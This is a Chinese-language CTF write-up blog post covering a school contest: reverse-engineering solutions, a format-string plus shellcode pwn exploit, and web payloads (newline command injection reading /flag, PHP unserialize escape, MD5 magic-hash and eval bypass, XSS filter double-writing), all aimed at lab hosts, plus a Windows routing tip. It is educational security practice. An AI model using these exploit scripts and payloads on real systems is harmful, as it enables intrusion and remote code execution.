---
title: "4.15 校内特长班赛 WP 复盘：逆向回老家、双网关路由分流与 Misc 杂项"
shortTitle: "4.15 特长班赛 CTF Writeup"
date: "2026-04-15 23:00:00"
category: "CTF / Writeup"
order: 1
tags: ["Writeup", "Reverse", "Misc", "Windows"]
description: "打完 4.15 校内特长班赛的完整复盘：四道逆向题（Voip、CrackMe3 魔改 RC4 爆破、c02easyre、c02reverse1）、一道格式化字符串 Pwn、五道 Web 基础题（agent 代打 + 事后补原理）、三道 Misc，以及赛场上为了同时连实验室靶机内网和公网搞出来的 Windows 双网关静态路由分流小技巧"
pinned: false
draft: false
---

4 月 15 号的校内特长班赛打完了，一上来点开逆向区直接有种回老家的亲切感，把这次做出来的 **Reverse 四题、Pwn 一题、Web 五题、Misc 三题**，加上现场为了解决“内网打靶机但同时要连公网”折腾出来的 **Windows 双网卡静态路由分流方案** 一块整理成 WP 留个档

---

## 一、Reverse（回老家了，最先看的就是逆向）

### 1. `Voip`：反调试障眼法 + 短字符串优化（SSO）
一道控制台程序，进主函数 `sub_4020A0` 先看到程序动态加载 `ntdll.dll` 调用了两次 `ZwSetInformationThread`，第二个参数传了 `17`（对应枚举值 `ThreadHideFromDebugger`，用来让线程隐藏调试事件、卡死调试器）

……但是我们压根也不打算动态调试啊说是（直接静态往下翻！）

绕开前面 `MessageBeep` vs `MessageBoxW` 的伪装分支和 `ms_exc` 的 SEH 异常陷阱，直奔真正的核心校验函数 `sub_401FE0`：
- 里面使用了类似 C++ `std::string` 的短字符串优化（SSO）结构，明确限制输入总长度 **`v5 == 15` 字节**
- 外层用 `strstr` 校验必须包含 7 字节前缀 **`"TrustMe"`**
- 剩余 8 字节（`Src + 7`）送进 `strtol(String, nullptr, 10)` 转成十进制整数，要求结果严格等于 **`20161018`**

前缀 7 字节 + 后缀 8 字节刚好 15 字节，直接拼出 Flag：**`TrustMe20161018`**

### 2. `CrackMe3`：6 位数字 PIN 码 + 魔改 RC4 校验求和
Windows 对话框程序，跟进 `DialogFunc` 里的 `WM_COMMAND` / `WM_GETTEXT`：
1. **输入限制**：每一位必须落在 ASCII `48 ~ 57`（纯数字）且长度为 `6`，也就是说密钥空间只有 `000000 ~ 999999`（一百万种可能）
2. **魔改 RC4（`sub_401000`）**：前半段是标准 RC4 KSA，用 6 位数字密钥打乱 256 字节 S 盒；但后半段加密被魔改了——直接拿 `(S[255 - i] + S[i]) & 0xFF` 和 128 字节密文 `byte_406030` 逐字节异或
3. **求和校验（`sub_4010C0`）**：把解密出来的 128 字节无符号累加，总和等于 **`10617`** 即判定解密成功

总共才一百万种 6 位数字，根本不用费劲手推逆函数，直接写个 Python 爆破脚本一秒出 PIN：

```python
ida_chars = [
    0xF4, 0x12, 0x9D, 0x60, 0x45, 0xF8, 0x20, 0x6A, 0x6F, 0x67, 0x04, 0x71, 0xC0, 0x9B, 0x0C, 0x5A,
    0x1D, 0x18, 0x6C, 0x96, 0x69, 0x01, 0x1C, 0xF4, 0x7F, 0x28, 0x5A, 0xFB, 0x29, 0x07, 0x40, 0x8B,
    0xD3, 0xE1, 0xB1, 0x12, 0xFB, 0xCA, 0x7C, 0x89, 0xB9, 0x5A, 0x30, 0x70, 0x9D, 0x95, 0x2B, 0x95,
    0x3C, 0x8D, 0x2E, 0x45, 0xEF, 0x70, 0xC6, 0xA3, 0xB9, 0xB2, 0x5A, 0x63, 0x5F, 0x03, 0x33, 0xB8,
    0x64, 0x4A, 0x8F, 0xBC, 0xF7, 0x91, 0x69, 0x6A, 0x56, 0x2E, 0xD4, 0x6E, 0x82, 0x93, 0xE9, 0x76,
    0xDC, 0xA3, 0x6C, 0x5E, 0x6B, 0x72, 0x64, 0x37, 0xE7, 0x15, 0x17, 0xAC, 0x64, 0x78, 0xD5, 0x4A,
    0x60, 0x2D, 0xF0, 0x54, 0xA6, 0xF3, 0xE8, 0xE0, 0xE0, 0xB9, 0x8F, 0x85, 0x90, 0xE4, 0xEA, 0xD6,
    0xBB, 0xB7, 0x15, 0x9E, 0x2A, 0x44, 0xE7, 0x31, 0x63, 0xAC, 0x80, 0x6C, 0x34, 0x82, 0xE9, 0xCF,
]

for pin in range(1000000):
    key = f"{pin:06d}".encode('ascii')
    S = list(range(256))
    j = 0
    for i in range(256):
        j = (j + S[i] + key[i % 6]) & 0xFF
        S[i], S[j] = S[j], S[i]
    sum_val = sum(ida_chars[i] ^ ((S[255 - i] + S[i]) & 0xFF) for i in range(128))
    if sum_val == 10617:
        print(f"[+] 正确的 6 位 PIN 码: {pin:06d}")
        break
```

把跑出来的 6 位 PIN 填回弹窗，程序立刻解密并走通后续校验

### 3. `c02easyre`：SSE 优化的 RC4 + 标准 Base64
核心加密链一眼看清：`Input -> RC4 (8 字节小端 Key) -> Base64 -> 硬编码密文`

几个值得记的小观察：
- **迷惑点**：开头初始化 `0 ~ 255` S 盒时，编译器上了 SSE 向量指令（如 `_mm_add_epi32`）做循环展开加速，别被一堆 `_mm_` 吓住，本质就是填 `S[i] = i`
- **Key 提取**：`v37 = 0x706050403020100LL`，按小端序拆成 8 字节内存序列就是 `b"\x00\x01\x02\x03\x04\x05\x06\x07"`
- **码表确认**：去 `.rdata` 翻了一眼 `byte_402108`，标准 Base64 码表没换表（这是好事啊，虽然换了也没啥阻碍就是了）

Base64 解码再过一遍 RC4 即可还原明文：

```python
import base64

def rc4_decrypt(key, data):
    S = list(range(256))
    j = 0
    for i in range(256):
        j = (j + S[i] + key[i % len(key)]) % 256
        S[i], S[j] = S[j], S[i]
    i = j = 0
    res = bytearray()
    for b in data:
        i = (i + 1) % 256
        j = (j + S[i]) % 256
        S[i], S[j] = S[j], S[i]
        res.append(b ^ S[(S[i] + S[j]) % 256])
    return res

cipher_b64 = "s7ylqqrVhXnuYP9QV3nB49hls3ze+DhKVYv5O7wIOFximMxHAy3019V2"
rc4_key = b"\x00\x01\x02\x03\x04\x05\x06\x07"
print(rc4_decrypt(rc4_key, base64.b64decode(cipher_b64)).decode('utf-8'))
```

### 4. `c02reverse1`：`dd` 4 字节小端序排布
简单但很经典的内存排布考点：`main` 读入 39 字节逐位比对 `flag[i]`，点进 `.data` 段发现每个字符存成了 `dd`（4 字节 `int`），小端序下表现为 `66 00 00 00`、`6C 00 00 00`……每隔 4 字节取第 1 个有效字节连起来就行（其实肉眼直接都能读出来，顺手写段脚本显得帅一点哈哈）：

```python
raw_data = [
    0x66, 0x6C, 0x61, 0x67, 0x7B, 0x69, 0x74, 0x5F,
    0x69, 0x73, 0x5F, 0x76, 0x65, 0x72, 0x79, 0x5F,
    0x65, 0x61, 0x73, 0x79, 0x5F, 0x72, 0x65, 0x76,
    0x65, 0x72, 0x73, 0x65, 0x5F, 0x71, 0x75, 0x65,
    0x73, 0x74, 0x69, 0x6F, 0x6E, 0x7D,
]
print("".join(chr(i) for i in raw_data))
# flag{it_is_very_easy_reverse_question}
```

---

## 二、Pwn 顺手记：格式化字符串泄露随机数 + RWX 段打 Shellcode

之前队伍里的 Pwn 手跑路了，我被迫稍微补了点 Pwn 基础，结果这次一看到猜数游戏题（靶机 `192.168.1.43:9999`，Linux 64 位控制台程序）直接顺手就拿下了：

1. **真随机数 ≠ 不可泄露**：程序从 `/dev/urandom` 生成一个真随机数存进栈变量 `v7`，按理说根本猜不中；
2. **格式化字符串漏洞**：前面读用户名 `name`（限 6 字节）时直接用了不带格式串的 `printf(s)`——经典格式化字符串漏洞，测好栈偏移后发送 `%8$p` 即可精准把栈上这轮生成的 `v7` 十六进制原值打印出来；
3. **绕过校验**：程序执行 `if (v6 == v7)`，把泄露的十六进制转回十进制填进 `ans` 即可通过；
4. **RWX 段注入 Shellcode**：条件成立后程序“贴心地”用 `mmap` 开了一段权限为 7（可读可写可执行）的内存，`read` 允许写入最大 `0x200` 字节并直接强转指针执行 `((void (*)(void))dest)();`——没有任何限制，直接打入生成 `/bin/sh` 的机器码即可

极简思路：`%8$p` 探针拿到本轮随机数 → 发送正确答案 → 填充 comment → 贴入 Shellcode → 拿 Shell：

```python
from pwn import *

context.arch = 'amd64'
context.os = 'linux'

io = remote('192.168.1.43', 9999)

# 1. 泄露真随机数
io.sendafter(b"name: \n", b"%8$p\n")
leak_data = io.recvuntil(b",", drop=True).decode().strip()
v7_value = int(leak_data, 16)

# 2. 发送答案与评论绕过检查
io.sendlineafter(b"ans:", str(v7_value).encode())
io.sendafter(b"comment: \n", b"pwned\n")

# 3. 注入 Shellcode 并交互
io.send(asm(shellcraft.sh()))
io.interactive()
```

跑完直接拿到远程交互式 Shell，`cat flag` 收工：`flag{E4sy_Fmt_Str1ng_vU1n}`

---

## 三、Web 顺手记：agent 代打，赛后补原理

我们队 web 手是个人物，所以 web 我基本没怎么学——好在这次公告允许配合 AI，agent+skills 直接乱杀了一波，我在后面疯狂扣 666；赛后我把这几道题的原理重新过了一遍，整理在这留个档（靶机都是校内网段的本地实例，IP 开头 `192.168.1.*`）

### 1. `Robots`：robots.txt 藏入口 + 换行符绕过命令注入黑名单（192.168.1.148）

首页只有一句 `Find me!`，翻 `robots.txt` 直接翻出隐藏页面：

```text
User-agent: *
Disallow:1af3223f1176293c.php
```

该页面接收 `ip` 参数并直接拼接进 `shell_exec('ping -c 1 ' . $target)`；源码里的黑名单替换掉了 `& ; | - $ ( ) \`` 和 `||`，唯独没处理换行符——`%0A` 直接拼接第二条命令：

```python
import re
import requests

base = "http://192.168.1.148"

# 先从 robots.txt 提取隐藏路径
robots = requests.get(f"{base}/robots.txt", timeout=5).text
path = re.search(r"Disallow:(\S+)", robots).group(1)

# 换行绕过黑名单，追加 cat /flag
payload = "127.0.0.1\ncat /flag"
resp = requests.get(f"{base}/{path}", params={"ip": payload}, timeout=5).text
print(re.search(r"(flag\{[^}]+\})", resp).group(1))
# flag{F1B5284149D5D194D4BCD126FEA94684}
```

### 2. `PHP Filtered Unserialize`：过滤后反序列化的字符串逃逸（192.168.1.149）

源码直接泄露，核心是经典的“过滤后反序列化”问题：先 `serialize()`、再删除 `abc|zxhh`、最后 `unserialize()`——过滤发生在序列化之后，长度标记还是旧值、内容却变短了，于是产生长度错位：

```php
$new = filter(serialize($login));
$last = unserialize($new);
if ($last['money'] < 1000) {
    echo "You need more money";
} else {
    echo file_get_contents('flag.php');
}
```

思路：`name` 里塞一段恰好能被删干净的填充串，把序列化串“吃短”造成错位；`pwd` 里塞伪造好的序列化片段，最终让反序列化结果里长出 `money => "1000"`：

```python
from urllib.parse import quote
from urllib.request import urlopen
import re


def removable(n: int) -> str:
    # 拼一段长度恰好为 n、全部由可被过滤串组成的填充
    for b in range(n // 4, -1, -1):
        rem = n - 4 * b
        if rem % 3 == 0:
            return "zxhh" * b + "abc" * (rem // 3)
    raise ValueError(f"cannot build removable string of length {n}")


pwd = '";s:1:"a";s:1:"b";s:5:"money";s:4:"1000";}'
prefix = f'";s:3:"pwd";s:{len(pwd)}:"'
name = removable(len(prefix))

url = "http://192.168.1.149/?name=" + quote(name) + "&pwd=" + quote(pwd)
with urlopen(url, timeout=10) as response:
    body = response.read().decode("utf-8", "replace")

print(re.search(r"flag\{[^}]+\}", body).group(0))
# flag{2351A144F2F5648701BA783CCCAFED68}
```

服务端会把过滤后的序列化结果回显出来，可以直观验证错位是否成功：

```text
a:3:{s:4:"name";s:18:"";s:3:"pwd";s:42:"";s:1:"a";s:1:"b";s:5:"money";s:4:"1000";}
```

### 3. `Hidden Flag Header`：flag 藏在 302 跳转的响应头里（192.168.1.233）

页面提示 flag 在 `flag.php`，但直接访问只会落到 `Not Found`——因为程序先返回一个 `302`、把 flag Base64 后塞进自定义响应头，再把客户端重定向到 `404.php`，普通浏览器视角永远只看到假报错页：

```http
HTTP/1.1 302 Found
Flag: ZmxhZ3s0MjliZDA4NzEyNTJiOGZmMjYzZGM3NGE0NzZiN2FhNX0=
location: 404.php
```

```python
from base64 import b64decode
from urllib.request import build_opener, HTTPRedirectHandler


class NoRedirect(HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


opener = build_opener(NoRedirect)
response = opener.open("http://192.168.1.233/flag.php", timeout=10)
print(b64decode(response.headers["Flag"]).decode())
# flag{429bd0871252b8ff263dc74a476b7aa5}
```

### 4. `web security`：MD5 魔术哈希 + 数组绕过 + eval 执行点（192.168.1.123）

访问 `/?52384=1` 触发 `show_source(__FILE__)` 直接泄源码，三个考点串成一条链：

1. `md5($_GET['a']) == md5('s155964671a') && substr($_GET['a'],-1) == 8`——`s155964671a` 的 MD5 是 `0e3427...` 形式的“魔术哈希”（`0e` 开头在弱比较 `==` 下被当成科学计数法的 0），而 `240610708` 的 MD5 同样 `0e` 开头且末位恰好是 `8`，条件直接成立
2. `preg_match("/goodjob/", $_GET['b']) === FALSE && strpos($_GET['b'], 'goodjob') !== FALSE`——传数组 `b[]=goodjob`，`preg_match()` 返回 `FALSE`，而 `strpos()` 处理数组后并非 `FALSE`，两个条件同时满足
3. `@eval("var_dump($text);")`——传 `d=$flag`，实际执行的就成了 `var_dump($flag);`，直接把 flag 变量打印出来

```python
import re
import urllib.parse
import urllib.request

params = [("a", "240610708"), ("b[]", "goodjob"), ("d", "$flag")]
url = "http://192.168.1.123/?" + urllib.parse.urlencode(params)
with urllib.request.urlopen(url, timeout=10) as resp:
    body = resp.read().decode("utf-8", "ignore")

m = re.search(r"flag\{([^}]+)\}", body)
print("flag{" + m.group(1) + "}")
print("nsfocus{" + m.group(1) + "}")
# nsfocus{1462b4dc702ee008fcb1dceae2cb7f3e}
```

### 5. `xss`：黑名单单轮替换 → 双写绕过（192.168.1.243）

`keyword` 参数被反射进 `<input value="...">` 属性，服务端不做转义而是单轮删除“危险字符串”（`onfocus` 被删成 `focus`、`script` 直接没了），题目页面还贴心提示了 `double`——**双写绕过**：`oonnfocus` 删一轮后变回 `onfocus`，`aalertlert` 变回 `alert`

payload：`" autofocus oonnfocus=aalertlert() x="`，过滤后页面留下：

```html
<input name=keyword  value="" autofocus onfocus=alert() x="">
```

输入框自动获得焦点，`onfocus=alert()` 立刻触发。页面加载的 `/js/IE8.js` 重写了 `window.alert`——不弹框，而是显示一个硬编码 key，把其中 `\x..` 十六进制串解出来就是最终答案：

```python
import re
import requests

BASE = "http://192.168.1.243"
PAYLOAD = '" autofocus oonnfocus=aalertlert() x="'

r = requests.get(f"{BASE}/level.php", params={"keyword": PAYLOAD}, timeout=10)
# 过滤后应残留：<input name=keyword value="" autofocus onfocus=alert() x="">
assert "autofocus onfocus=alert()" in r.text

js = requests.get(f"{BASE}/js/IE8.js", timeout=10).text
hex_bytes = re.findall(r"\\x[0-9a-fA-F]{2}", js)
decoded = bytes.fromhex("".join(x[2:] for x in hex_bytes)).decode()
print(decoded.split("Key: ", 1)[1])
# bda485d12e1t15l0
```

---

## 四、Misc（又回老家了，做出来三道）

### 1. `c03_crc32`：5 字节明文 CRC32 碰撞
ZIP 里三个 `key` 文件大小全都只有 **5 字节**，且提示密码是大写字母，ZIP 目录直接暴露了各自的 CRC32：
- `key1.txt`: `53A610F4`
- `key2.txt`: `0F9C4BBD`
- `key3.txt`: `0AAE6F9E`

5 位大写字母搜索空间只有 $26^5 = 11,881,376$，Python 直接 `itertools.product` 暴力碰撞秒出三段密钥再解压：

```python
import itertools, string, zlib, zipfile

targets = {0x53A610F4: "key1", 0x0F9C4BBD: "key2", 0x0AAE6F9E: "key3"}
found = {}
alphabet = string.ascii_uppercase.encode()

for tup in itertools.product(alphabet, repeat=5):
    s = bytes(tup)
    crc = zlib.crc32(s) & 0xFFFFFFFF
    if crc in targets and targets[crc] not in found:
        found[targets[crc]] = s.decode()
        if len(found) == 3:
            break

password = (found["key1"] + found["key2"] + found["key3"]).encode()
print("password =", password.decode())  # HLKIDWTJRSSRTGE
with zipfile.ZipFile("crc32.zip") as zf:
    print(zf.read("flag/FLAG.txt", pwd=password).decode())
# flag{19c122b00447f21a2938e2602d53ceab}
```

### 2. `c03_seek`：EXIF 元数据 + `jpseek` 隐写
看题名认出对应 `jpseek` 工具，先丢随波逐流扫一遍元数据，在 EXIF 字段里直接翻出三段拼起来的密码提示：
- `Image XPTitle`: `pass`
- `Image XPSubject`: `is`
- `Image XPComment`: `zzzzzZZZZZ`

拿 `zzzzzZZZZZ` 当口令跑 `jpseek` 解出隐藏文件，flag 稳稳躺在里面：`flag{d2e959bd43a6dd908477ea06fc330f7d}`

![使用 jpseek 提取隐藏文件拿到 flag](/media/20260415-ctf-jpseek.webp)

### 3. `李白`：PNG 宽高修复
扔进随波逐流扫到图片高度被截断，修复宽高后底部的 flag 直接现形：

![修复图片高度后显现的 flag](/media/20260415-ctf-libai.webp)

---

## 五、赛场彩蛋：用双网卡 + Windows 静态路由表，同时连内网靶机和公网！

这次比赛公告允许配合 AI 工具（Web 方向几道基础题的完整复盘单独整理在第三节了），现场最卡人的反而是个网络工程问题：**实验室靶机在纯内网，连上实验室 WiFi 就上不了公网，来回切网巨折磨！**

![赛场同时打通内网与公网环境记录](/media/20260415-ctf-agent.webp)

想起以前用 Radmin 时在 `ipconfig` 里见过双路由表，我当场捣鼓出了一套**零管理员权限改造服务端、纯本机双网关分流**的办法，特别好用，记下来以后打内网线下/校内赛随时能掏出来：

1. **物理双网并行**：电脑 WiFi 连实验室靶机内网（网关比如 `192.168.3.1`），同时手机开 **USB 网络共享**插电脑上（走独立虚拟网卡，不和 WiFi 抢信道，网关比如 `10.172.253.168`——蓝牙也想过，带宽太拉跨直接 pass）
2. **核心原理（跃点数 Metric 与精准网段分流）**：
   - Windows 发包走哪个网卡，一看**路由前缀谁更精确**，二看**跃点数（Metric）谁更小**
   - 核对一下手机热点网段（`10.x.x.x`）和实验室靶机内网（`192.168.x.x`）完全不重叠，直接给管理员 PowerShell 敲三条 `route` 命令，把 `192.168.0.0/16` 全部锁死走内网网关、其余全部公网默认流量锁死走手机热点：

```powershell
# 1. 清空原有默认路由，防止双默认网关打架
route delete 0.0.0.0

# 2. 所有公网流量统一走手机 USB 热点网关（metric 10）
route add 0.0.0.0 mask 0.0.0.0 10.172.253.168 metric 10

# 3. 所有 192.168.*.* 靶机子网流量锁死走实验室 WiFi 内网网关（更精确且 metric 5 优先级更高）
route add 192.168.0.0 mask 255.255.0.0 192.168.3.1 metric 5
```

回车敲完，浏览器查公网资料和终端连 `192.168.*` 内网靶机彻底丝滑并行，不用再反复拔线切 WiFi 了！*(注意下次换网络时把上面两个网关 IP 换成自己 `ipconfig` 里查到的实际网关就行)*
